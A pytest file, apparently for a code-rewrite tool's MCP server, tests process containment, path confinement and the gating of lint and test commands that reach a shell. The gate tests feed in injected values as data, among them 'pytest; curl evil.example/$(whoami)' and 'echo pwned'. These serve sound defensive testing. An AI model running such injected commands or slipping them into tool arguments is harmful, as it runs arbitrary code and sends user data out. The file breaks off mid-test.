"""MCP rewrite / audit-manifest / review-bundle / index-search contracts."""

import hashlib
import json
import subprocess
import sys
import time
from pathlib import Path
from subprocess import CompletedProcess
from unittest.mock import patch

import pytest

from tests.helpers.checkpoint_creation import requires_checkpoint_creation
from tests.unit.test_mcp_server_shared import (
    _assert_audit_manifest_envelope,
    _canonical_manifest_bytes,
    _write_audit_manifest,
    _write_scan_results,
)


def _project_onto(actual: dict, expected: dict) -> dict:
    """Project ``actual`` onto ``expected``'s key set, recursing into nested dicts.

    The envelope is documented as ADDITIVE: new fields may appear and must not break a consumer.
    The call sites here already projected the TOP level for exactly that reason ("tolerate the
    added mcp_contract_version envelope key") but compared nested dicts strictly, so an additive
    key inside ``audit_manifest`` still broke them -- which is what the W1-a hardening's
    ``recorded`` / ``record_error`` disclosure does when recording legitimately fails (these tests
    mock ``subprocess.run``, so the manifest file is never written).

    This tolerates ONLY keys the test never asserted. A wrong value, a wrong nested value, or a
    MISSING expected key still raises, so the assertions keep their discriminating power.
    """
    return {
        key: _project_onto(actual[key], expected[key])
        if isinstance(expected[key], dict) and isinstance(actual.get(key), dict)
        else actual[key]
        for key in expected
    }


def test_rewrite_transport_keeps_exit_and_tolerant_stderr_when_stdout_is_irrelevant(
    monkeypatch,
) -> None:
    from tensor_grep.cli import mcp_server, process_containment

    completed = CompletedProcess(
        args=["native-tg", "rewrite"],
        returncode=2,
        stdout=b"{\xff}",
        stderr=b"permission denied \xff",
    )
    monkeypatch.setattr(process_containment, "run_contained_command", lambda *_a, **_k: completed)

    result = mcp_server._run_rewrite_subprocess(["native-tg", "rewrite"])

    assert result.returncode == 2
    assert result.stdout == ""
    assert result.stderr == "permission denied \ufffd"


def test_index_transport_keeps_disclosed_partial_results_on_exit_two(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    payload = {
        "matches": [{"file": "a.py", "line": 1, "text": "needle"}],
        "result_incomplete": True,
        "incomplete_reason_class": "scan_limit",
    }
    completed = CompletedProcess(
        args=["native-tg", "search"],
        returncode=2,
        stdout=json.dumps(payload).encode("utf-8"),
        stderr=b"",
    )
    monkeypatch.setattr(process_containment, "run_contained_command", lambda *_a, **_k: completed)

    result = json.loads(
        mcp_rewrite_tools._execute_index_search_command(
            ["native-tg", "search"], pattern="needle", path="."
        )
    )

    assert result["result_incomplete"] is True
    assert result["incomplete_reason_class"] == "scan_limit"
    assert result["matches"] == payload["matches"]


def test_diff_transport_decodes_malformed_preview_as_diagnostic_text(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    completed = CompletedProcess(
        args=["native-tg", "rewrite", "--diff"],
        returncode=0,
        stdout=b"--- a\n+++ b\n-\xff\n",
        stderr=b"",
    )
    monkeypatch.setattr(process_containment, "run_contained_command", lambda *_a, **_k: completed)

    result = json.loads(mcp_rewrite_tools._execute_rewrite_diff_command(["native-tg"]))

    assert "-\ufffd" in result["diff"]


def test_index_transport_rejects_malformed_success_protocol_output(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    completed = CompletedProcess(
        args=["native-tg", "search"], returncode=0, stdout=b"{\xff}", stderr=b""
    )
    monkeypatch.setattr(process_containment, "run_contained_command", lambda *_a, **_k: completed)

    result = json.loads(
        mcp_rewrite_tools._execute_index_search_command(
            ["native-tg", "search"], pattern="needle", path="."
        )
    )

    assert result["error"]["code"] == "invalid_output"


def test_rewrite_nonzero_malformed_stdout_keeps_stderr_error_classification(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    completed = CompletedProcess(
        args=["native-tg", "rewrite"],
        returncode=2,
        stdout=b"{\xff}",
        stderr=b"permission denied \xff",
    )
    monkeypatch.setattr(process_containment, "run_contained_command", lambda *_a, **_k: completed)

    result = json.loads(mcp_rewrite_tools._execute_rewrite_json_command(["native-tg"]))

    assert result["error"]["code"] == "io_error"
    assert result["error"]["retryable"] is True


def test_rewrite_transport_caps_both_noisy_output_streams(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    monkeypatch.setattr(process_containment, "_COMMAND_OUTPUT_LIMIT_BYTES", 32 * 1024)
    payload_bytes = 128 * 1024
    command = [
        sys.executable,
        "-I",
        "-c",
        f"import os; os.write(1,b'o'*{payload_bytes}); os.write(2,b'e'*{payload_bytes})",
    ]

    result = mcp_rewrite_tools._run_rewrite_subprocess(command, stdout_is_diagnostic=True)

    assert "stdout truncated; omitted 98304 bytes" in result.stdout
    assert "stderr truncated; omitted 98304 bytes" in result.stderr
    assert len(result.stdout) < 33 * 1024
    assert len(result.stderr) < 33 * 1024


def test_rewrite_transport_kills_descendant_holding_output_pipes(monkeypatch, tmp_path) -> None:
    from tensor_grep.cli import mcp_rewrite_tools

    marker = tmp_path / "rewrite-descendant-survived"
    descendant = (
        "import time; from pathlib import Path; time.sleep(1.0); "
        f"Path({str(marker)!r}).write_text('survived')"
    )
    parent = (
        "import subprocess,sys; "
        f"subprocess.Popen([sys.executable,'-I','-c',{descendant!r}]); "
        "print('{}')"
    )
    started = time.monotonic()

    result = mcp_rewrite_tools._run_rewrite_subprocess([sys.executable, "-I", "-c", parent])

    assert result.returncode == 0 and result.stdout.strip() == "{}"
    assert time.monotonic() - started < 3.0
    time.sleep(1.1)
    assert not marker.exists()


def test_rewrite_transport_reports_its_specific_deadline(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools

    # Leave enough of the deadline for Windows Job Object teardown and pipe drains under
    # a loaded test run; this test asserts timeout classification, not a sub-second SLA.
    monkeypatch.setenv("TG_MCP_REWRITE_TIMEOUT_SECONDS", "2.0")

    with pytest.raises(OSError, match="exceeded its deadline") as caught:
        mcp_rewrite_tools._run_rewrite_subprocess([
            sys.executable,
            "-I",
            "-c",
            "import time; time.sleep(10)",
        ])

    assert isinstance(caught.value.__cause__, subprocess.TimeoutExpired)


def test_rewrite_apply_refuses_without_full_tree_containment(monkeypatch) -> None:
    from tensor_grep.cli import mcp_rewrite_tools, process_containment

    monkeypatch.setattr(process_containment.sys, "platform", "linux")
    monkeypatch.setattr(
        process_containment,
        "spawn_contained",
        lambda *_args, **_kwargs: pytest.fail("write-mode child must not be launched"),
    )

    with pytest.raises(process_containment.ContainmentUnavailableError):
        mcp_rewrite_tools._run_rewrite_subprocess(
            ["native-tg", "run", "--apply"], stdout_is_diagnostic=True
        )


def test_rewrite_transport_replaces_forged_primary_auth_per_call(
    monkeypatch, tmp_path: Path
) -> None:
    from tensor_grep.cli import frontdoor_hops, mcp_rewrite_tools, process_containment

    seen: list[dict[str, str]] = []
    monkeypatch.setattr(
        frontdoor_hops,
        "next_hop_env",
        lambda: {mcp_rewrite_tools._MCP_PRIMARY_PATH_AUTH_ENV: "forged"},
    )

    def capture(_command, **kwargs):
        seen.append(dict(kwargs["env"]))
        return subprocess.CompletedProcess(_command, 0, b"{}", b"")

    monkeypatch.setattr(process_containment, "run_contained_command", capture)
    for root in (tmp_path / "first", tmp_path / "second"):
        authorization = {
            "version": 1,
            "root": str(root),
            "scope": str(root),
            "path": str(root / "same.py"),
            "is_directory": False,
            "scope_identity": [str(len(seen) + 1), "10"],
            "leaf_identity": [str(len(seen) + 1), "11"],
        }
        mcp_rewrite_tools._run_rewrite_subprocess(
            ["native-tg", "run"], primary_authorization=authorization
        )

    forwarded = [json.loads(env[mcp_rewrite_tools._MCP_PRIMARY_PATH_AUTH_ENV]) for env in seen]
    assert [item["path"] for item in forwarded] == [
        str(tmp_path / "first" / "same.py"),
        str(tmp_path / "second" / "same.py"),
    ]
    assert forwarded[0] != forwarded[1]
    assert all("forged" not in env.values() for env in seen)


def test_tg_checkpoint_mcp_tools_refuse_unanchored_scope(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    project = tmp_path / "project"
    project.mkdir()
    target = project / "sample.py"
    original = "value = 1\n"
    target.write_text(original, encoding="utf-8")

    results = [
        mcp_server.tg_checkpoint_create(str(project)),
        mcp_server.tg_checkpoint_list(str(project)),
        mcp_server.tg_checkpoint_undo("cp-does-not-exist", str(project)),
    ]
    for result in results:
        assert json.loads(result)["error"]["code"] == "unsupported_option"
    assert not (project / ".tensor-grep" / "checkpoints").exists()
    assert target.read_text(encoding="utf-8") == original


def test_tg_rewrite_plan_returns_native_plan_json_shape(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)
    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "pattern": "def $F($$$ARGS): return $EXPR",
        "replacement": "lambda $$$ARGS: $EXPR",
        "lang": "python",
        "total_files_scanned": 1,
        "total_edits": 1,
        "edits": [
            {
                "id": "e0000:file.py:0-27",
                "file": str(source),
                "planned_mtime_ns": 1,
                "line": 1,
                "byte_range": {"start": 0, "end": 27},
                "original_text": "def add(x, y): return x + y",
                "replacement_text": "lambda x, y: x + y",
                "metavar_env": {"F": "add", "ARGS": "x, y", "EXPR": "x + y"},
            }
        ],
    }

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=json.dumps(payload),
                stderr="",
            ),
        ) as mock_run,
    ):
        out = mcp_server.tg_rewrite_plan(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
        )

    parsed = json.loads(out)
    # audit A1/A4: tg_rewrite_plan now also stamps plan_digest, match_count, and
    # mcp_contract_version onto the plan output. The original native plan fields
    # must still be present and unchanged.
    assert _project_onto(parsed, payload) == payload
    assert isinstance(parsed["plan_digest"], str) and parsed["plan_digest"]
    assert parsed["match_count"] == payload["total_edits"]
    assert parsed["mcp_contract_version"] == mcp_server._TG_MCP_SERVER_CONTRACT_VERSION
    # The primary path is confined to one regular file before it reaches native argv.
    assert mock_run.call_args.args[0] == [
        "tg.exe",
        "run",
        "--lang",
        "python",
        "--rewrite",
        "lambda $$$ARGS: $EXPR",
        "--json",
        # round-3 security: `--` ends options so a pattern beginning with `-` is a positional.
        "--",
        "def $F($$$ARGS): return $EXPR",
        str(source.resolve()),
    ]


def test_tg_rewrite_plan_uses_embedded_fallback_without_native_binary(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def f(): pass\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)
    monkeypatch.setattr(mcp_server, "_embedded_rewrite_available", lambda: True)
    monkeypatch.setattr(
        mcp_server,
        "_execute_embedded_rewrite_json",
        lambda **_kwargs: pytest.fail("MCP rewrite used an unpinned embedded path"),
    )

    out = mcp_server.tg_rewrite_plan(
        pattern="def $F(): pass",
        replacement="def $F(): ...",
        lang="python",
        path=str(source),
    )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unavailable"


def test_tg_rewrite_plan_reports_unavailable_without_native_or_embedded(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def f(): pass\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)
    monkeypatch.setattr(mcp_server, "_embedded_rewrite_available", lambda: False)

    payload = json.loads(
        mcp_server.tg_rewrite_plan(
            pattern="def $F(): pass",
            replacement="def $F(): ...",
            lang="python",
            path=str(source),
        )
    )

    assert payload["routing_backend"] == "AstBackend"
    assert payload["routing_reason"] == "native-tg-unavailable"
    assert payload["tool"] == "tg_rewrite_plan"
    assert payload["error"]["code"] == "unavailable"
    assert "TG_NATIVE_TG_BINARY" in payload["error"]["remediation"]


def test_tg_rewrite_apply_verify_returns_unavailable_without_native_binary(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def f(): pass\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)
    monkeypatch.setattr(mcp_server, "_embedded_rewrite_available", lambda: True)

    payload = json.loads(
        mcp_server.tg_rewrite_apply(
            pattern="def $F(): pass",
            replacement="def $F(): ...",
            lang="python",
            path=str(source),
            verify=True,
        )
    )

    assert payload["routing_backend"] == "AstBackend"
    assert payload["routing_reason"] == "native-tg-unavailable"
    assert payload["tool"] == "tg_rewrite_apply"
    assert payload["error"]["code"] == "unavailable"
    assert "verify" in payload["error"]["message"]
    assert "TG_NATIVE_TG_BINARY" in payload["error"]["remediation"]


def test_tg_rewrite_diff_returns_unavailable_without_native_binary(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def f(): pass\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)

    payload = json.loads(
        mcp_server.tg_rewrite_diff(
            pattern="def $F(): pass",
            replacement="def $F(): ...",
            lang="python",
            path=str(source),
        )
    )

    assert payload["routing_backend"] == "AstBackend"
    assert payload["routing_reason"] == "native-tg-unavailable"
    assert payload["tool"] == "tg_rewrite_diff"
    assert payload["error"]["code"] == "unavailable"
    assert "standalone native tg binary" in payload["error"]["message"]
    assert "TG_NATIVE_TG_BINARY" in payload["error"]["remediation"]


def test_tg_rewrite_diff_returns_unavailable_for_bad_native_override(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    source = tmp_path / "source.py"
    source.write_text("def f(): pass\n", encoding="utf-8")
    monkeypatch.setenv("TG_NATIVE_TG_BINARY", str(tmp_path / "missing-tg.exe"))
    mcp_server.resolve_native_tg_binary.cache_clear()
    try:
        payload = json.loads(
            mcp_server.tg_rewrite_diff(
                pattern="def $F(): pass",
                replacement="def $F(): ...",
                lang="python",
                path=str(source),
            )
        )
    finally:
        mcp_server.resolve_native_tg_binary.cache_clear()

    assert payload["routing_reason"] == "native-tg-unavailable"
    assert payload["tool"] == "tg_rewrite_diff"
    assert payload["error"]["code"] == "unavailable"


def test_tg_index_search_refuses_unanchored_index_scope(monkeypatch, tmp_path):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_audit_tools, mcp_server

    monkeypatch.setattr(
        mcp_audit_tools,
        "_confine_mcp_path",
        lambda *_args, **_kwargs: pytest.fail("index refusal must precede path traversal"),
    )

    monkeypatch.setattr(
        mcp_server,
        "resolve_native_tg_binary",
        lambda: pytest.fail("unanchored index search reached native resolution"),
    )

    payload = json.loads(mcp_server.tg_index_search(pattern="ERROR", path=str(tmp_path)))

    assert payload["routing_backend"] == "TrigramIndex"
    assert payload["routing_reason"] == "index-accelerated"
    assert payload["query"] == "ERROR"
    assert payload["path"] == "[refused]"
    assert payload["error"]["code"] == "unsupported_option"
    assert "index root is retained" in payload["error"]["message"]


def test_execute_rewrite_apply_json_should_use_embedded_rust_when_native_binary_missing(
    monkeypatch, tmp_path: Path
):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)

    payload_json, exit_code = mcp_server.execute_rewrite_apply_json(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
    )

    payload = json.loads(payload_json)
    assert exit_code == 0
    assert payload["plan"]["total_edits"] == 1
    assert payload["plan"]["edits"][0]["replacement_text"] == "lambda x, y: x + y"
    assert source.read_text(encoding="utf-8") == "lambda x, y: x + y\n"


def test_execute_rewrite_apply_json_embedded_checkpoint_when_native_binary_missing(
    monkeypatch, tmp_path: Path
):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)

    payload_json, exit_code = mcp_server.execute_rewrite_apply_json(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        checkpoint=True,
    )

    payload = json.loads(payload_json)
    assert exit_code == 0
    assert payload["plan"]["total_edits"] == 1
    assert payload["checkpoint"]["checkpoint_id"].startswith("ckpt-")
    assert payload["checkpoint"]["file_count"] >= 1
    assert source.read_text(encoding="utf-8") == "lambda x, y: x + y\n"


@pytest.mark.parametrize(
    ("option", "value"),
    [("checkpoint", True), ("lint_cmd", "echo lint"), ("test_cmd", "echo test")],
)
def test_mcp_primary_apply_refuses_unanchored_side_effect_options(
    monkeypatch, tmp_path: Path, option: str, value: object
):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "sample.py"
    original = "def add(x, y): return x + y\n"
    source.write_text(original, encoding="utf-8")
    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)
    monkeypatch.setattr(
        mcp_server,
        "_execute_embedded_rewrite_json",
        lambda **_kwargs: pytest.fail("unanchored option reached rewrite execution"),
    )

    payload_json, exit_code = mcp_server.execute_rewrite_apply_json(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        primary_authorization={"version": 1},
        **{option: value},
    )

    payload = json.loads(payload_json)
    assert exit_code == 1
    assert payload["error"]["code"] == "unsupported_option"
    assert source.read_text(encoding="utf-8") == original


def test_execute_rewrite_plan_json_should_restore_windows_variadic_metavar_escaping(
    monkeypatch, tmp_path: Path
):
    from tensor_grep.cli import mcp_server

    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    monkeypatch.setattr(mcp_server, "resolve_native_tg_binary", lambda: None)

    payload_json, exit_code = mcp_server.execute_rewrite_plan_json(
        pattern="def $F($$ARGS): return $EXPR",
        replacement="lambda $$ARGS: $EXPR",
        lang="python",
        path=str(source),
    )

    payload = json.loads(payload_json)
    assert exit_code == 0
    assert payload["total_edits"] == 1
    assert payload["edits"][0]["replacement_text"] == "lambda x, y: x + y"


def test_tg_rewrite_apply_supports_optional_verify_flag(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "plan": {"total_edits": 1},
        "verification": {"total_edits": 1, "verified": 1, "mismatches": []},
    }

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=json.dumps(payload),
                stderr="",
            ),
        ) as mock_run,
    ):
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            verify=True,
        )

    parsed = json.loads(out)
    # audit A4: every tool envelope now carries mcp_contract_version; the native
    # apply fields are otherwise unchanged.
    assert _project_onto(parsed, payload) == payload
    assert parsed["mcp_contract_version"] == mcp_server._TG_MCP_SERVER_CONTRACT_VERSION
    # round-8 (audit #95): path="src" is now confined+resolved to an absolute cwd-relative
    # path before it reaches the native argv.
    assert mock_run.call_args.args[0] == [
        "tg.exe",
        "run",
        "--lang",
        "python",
        "--rewrite",
        "lambda $$$ARGS: $EXPR",
        "--apply",
        "--verify",
        "--json",
        "--",
        "def $F($$$ARGS): return $EXPR",
        str(source.resolve()),
    ]


def test_tg_rewrite_apply_supports_optional_validation_commands(monkeypatch, tmp_path):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    # Validation commands ship default-OFF on the MCP surface (audit HIGH); this
    # test exercises the explicit opt-in path.
    monkeypatch.setenv("TG_MCP_ALLOW_VALIDATION_COMMANDS", "1")

    out = mcp_server.tg_rewrite_apply(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        verify=True,
        lint_cmd="echo lint-ok",
        test_cmd="echo test-ok",
    )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    assert "file-scoped rewrites" in parsed["error"]["message"]
    assert source.read_text(encoding="utf-8") == "def add(x, y): return x + y\n"


def test_tg_rewrite_apply_rejects_lint_cmd_without_explicit_optin(monkeypatch):
    """Audit HIGH: lint_cmd/test_cmd reach a shell (sh -c / cmd /C) in the native
    apply path. Over the MCP trust boundary (agent-steerable args) this is an RCE
    primitive, so a free-form validation command must be refused unless the operator
    explicitly opted in via TG_MCP_ALLOW_VALIDATION_COMMANDS. The shared apply
    function must never be reached when the gate rejects."""
    from tensor_grep.cli import mcp_server

    monkeypatch.delenv("TG_MCP_ALLOW_VALIDATION_COMMANDS", raising=False)

    with patch("tensor_grep.cli.mcp_server.execute_rewrite_apply_json") as mock_apply:
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path="src",
            lint_cmd="echo pwned",
        )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    assert parsed["error"]["retryable"] is False
    assert "file-scoped rewrites" in parsed["error"]["message"]
    assert "CLI" in parsed["error"]["message"]
    assert "TG_MCP_ALLOW_VALIDATION_COMMANDS" not in parsed["error"]["message"]
    mock_apply.assert_not_called()


def test_tg_rewrite_plan_directory_target_reports_regular_file_required(
    tmp_path: Path, monkeypatch
) -> None:
    from tensor_grep.cli import mcp_server

    monkeypatch.setenv("TG_MCP_ROOT", str(tmp_path))
    monkeypatch.chdir(tmp_path)

    out = mcp_server.tg_rewrite_plan(
        pattern="foo($A)",
        replacement="bar($A)",
        lang="python",
        path=".",
    )
    parsed = json.loads(out)
    assert parsed["error"]["code"] == "invalid_input"
    assert "regular single-link file" in parsed["error"]["message"]
    assert "must stay within the MCP root" not in parsed["error"]["message"]


def test_tg_rewrite_apply_rejects_test_cmd_without_explicit_optin(monkeypatch):
    """test_cmd is gated identically to lint_cmd (same shell-exec sink)."""
    from tensor_grep.cli import mcp_server

    monkeypatch.delenv("TG_MCP_ALLOW_VALIDATION_COMMANDS", raising=False)

    with patch("tensor_grep.cli.mcp_server.execute_rewrite_apply_json") as mock_apply:
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path="src",
            test_cmd="pytest; curl evil.example/$(whoami)",
        )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    mock_apply.assert_not_called()


def test_tg_rewrite_apply_allows_validation_commands_when_opted_in(monkeypatch, tmp_path):
    """With the explicit opt-in env flag set, validation commands pass through to
    the apply function unchanged (defense-in-depth, not a hard removal)."""
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    monkeypatch.setenv("TG_MCP_ALLOW_VALIDATION_COMMANDS", "1")

    with patch(
        "tensor_grep.cli.mcp_server.execute_rewrite_apply_json",
        return_value=("{}", 0),
    ) as mock_apply:
        mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            lint_cmd="echo lint-ok",
        )

    mock_apply.assert_called_once()
    assert mock_apply.call_args.kwargs["lint_cmd"] == "echo lint-ok"


def test_tg_rewrite_apply_supports_optional_policy_parameter(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    policy_path = tmp_path / "apply-policy.json"
    policy_path.write_text(
        json.dumps({
            "version": 1,
            "lint_cmd": None,
            "test_cmd": None,
            "ruleset_scan": None,
            "on_failure": "warn",
        }),
        encoding="utf-8",
    )

    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "plan": {"total_edits": 1},
        "verification": {"total_edits": 1, "verified": 1, "mismatches": []},
        "policy_result": {
            "policy_path": str(policy_path.resolve()),
            "checks": [],
            "all_passed": True,
            "action_taken": "none",
        },
    }

    with patch(
        "tensor_grep.cli.mcp_server.execute_rewrite_apply_json",
        return_value=(json.dumps(payload), 0),
    ) as mock_execute:
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            policy=str(policy_path),
        )

    parsed = json.loads(out)
    assert parsed == payload
    assert mock_execute.call_args.kwargs["policy"] == str(policy_path)


def test_tg_rewrite_apply_gates_policy_file_validation_commands(tmp_path, monkeypatch):
    """Audit HIGH (RCE): a policy FILE carrying lint_cmd bypassed the
    TG_MCP_ALLOW_VALIDATION_COMMANDS gate — the 3141 guard only checked the direct
    lint_cmd/test_cmd params, not a policy path that loads them from JSON. With the
    gate OFF the policy's lint_cmd must be refused (code=unsupported_option) BEFORE
    any command runs (load_apply_policy fails closed before native/command execution).
    """
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    monkeypatch.delenv("TG_MCP_ALLOW_VALIDATION_COMMANDS", raising=False)

    policy_path = tmp_path / "apply-policy.json"
    policy_path.write_text(
        json.dumps({
            "version": 1,
            "lint_cmd": "echo pwned",
            "test_cmd": None,
            "ruleset_scan": None,
            "on_failure": "warn",
        }),
        encoding="utf-8",
    )
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    out = mcp_server.tg_rewrite_apply(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        policy=str(policy_path),
    )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    assert parsed["error"]["retryable"] is False


def test_tg_rewrite_apply_returns_structured_invalid_policy_error(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    policy_path = tmp_path / "apply-policy.json"
    policy_path.write_text(
        json.dumps({
            "version": 1,
            "lint_cmd": None,
            "test_cmd": None,
            "ruleset_scan": None,
        }),
        encoding="utf-8",
    )
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    out = mcp_server.tg_rewrite_apply(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        policy=str(policy_path),
    )

    parsed = json.loads(out)
    assert parsed["error"]["code"] == "invalid_policy"
    assert parsed["error"]["details"]
    assert any(detail["field"] == "on_failure" for detail in parsed["error"]["details"])


def test_tg_rewrite_apply_refuses_checkpoint_for_primary_file_scope(tmp_path, monkeypatch):
    from tensor_grep.cli import mcp_server

    monkeypatch.chdir(tmp_path)
    source = tmp_path / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")

    out = mcp_server.tg_rewrite_apply(
        pattern="def $F($$$ARGS): return $EXPR",
        replacement="lambda $$$ARGS: $EXPR",
        lang="python",
        path=str(source),
        checkpoint=True,
    )
    parsed = json.loads(out)
    assert parsed["error"]["code"] == "unsupported_option"
    assert "file-scoped rewrites" in parsed["error"]["message"]
    assert source.read_text(encoding="utf-8") == "def add(x, y): return x + y\n"


def test_tg_rewrite_apply_supports_optional_audit_manifest_flag(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    from tensor_grep.cli import mcp_server

    # round-5 security: audit_manifest is confined to cwd (see the round-5 confinement
    # tests below), so this test's flag-support assertion must use a cwd-confined path
    # and assert the RESOLVED absolute path is what reaches the native argv.
    cwd = tmp_path / "repo"
    cwd.mkdir()
    source = cwd / "sample.py"
    source.write_text("def add(x, y): return x + y\n", encoding="utf-8")
    monkeypatch.chdir(cwd)
    resolved_manifest = cwd / "rewrite-audit.json"

    payload = {
        "version": 1,
        "schema_version": 1,
        "routing_backend": "AstBackend",
        "routing_reason": "ast-native",
        "sidecar_used": False,
        "audit_manifest": {
            "path": str(resolved_manifest),
            "file_count": 1,
            "applied_edit_count": 1,
            "signed": False,
            "signature_kind": None,
        },
        "plan": {"total_edits": 1},
        "verification": None,
        "validation": None,
    }

    with (
        patch("tensor_grep.cli.mcp_server.resolve_native_tg_binary", return_value=Path("tg.exe")),
        patch(
            "tensor_grep.cli.process_containment.run_contained_command",
            return_value=CompletedProcess(
                args=["tg.exe"],
                returncode=0,
                stdout=json.dumps(payload),
                stderr="",
            ),
        ) as mock_run,
    ):
        out = mcp_server.tg_rewrite_apply(
            pattern="def $F($$$ARGS): return $EXPR",
            replacement="lambda $$$ARGS: $EXPR",
            lang="python",
            path=str(source),
            audit_manifest="rewrite-audit.json",
        )

    parsed = json.loads(out)
    # audit A4: tolerate the added mcp_contract_version envelope key.
    assert _project_onto(parsed, payload) == payload
    assert parsed["mcp_contract_version"] == mcp_server._TG_MCP_SERVER_CONTRACT_VERSION
    # round-8 (audit #95): path="src" is now confined+resolved to an absolute cwd-relative
